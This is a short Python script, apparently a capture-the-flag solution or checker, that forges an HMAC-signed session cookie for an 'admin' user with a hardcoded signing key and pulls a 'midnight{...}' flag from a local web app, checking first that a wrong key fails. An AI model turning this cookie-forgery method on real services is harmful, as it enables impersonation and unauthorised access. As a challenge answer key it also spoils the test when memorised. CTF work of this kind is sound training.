#!/usr/bin/env python3

import requests
import hmac
import json
import sys
import re

base_url = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:5000'

SIGN_KEY = 'style_font_color'

def forge_cookie(data, key):
    json_data = json.dumps(data).encode('ascii')
    h = hmac.new(key.encode('ascii'), json_data, digestmod='sha256')
    json_hmac = h.digest()
    return (json_hmac + json_data).hex()

# This should not work
forged_cookie = forge_cookie({'user_id':1, 'user_name':'admin'}, SIGN_KEY[:-1])
r = requests.get(base_url + '/posts', cookies={'session': forged_cookie})
assert 'midnight{' not in r.text


# This should work
forged_cookie = forge_cookie({'user_id':1, 'user_name':'admin'}, SIGN_KEY)
r = requests.get(base_url + '/posts', cookies={'session': forged_cookie})
assert 'midnight{' in r.text
flag = re.search('midnight{[^}]*}', r.text).group(0)
print(f'Flag: {flag}')
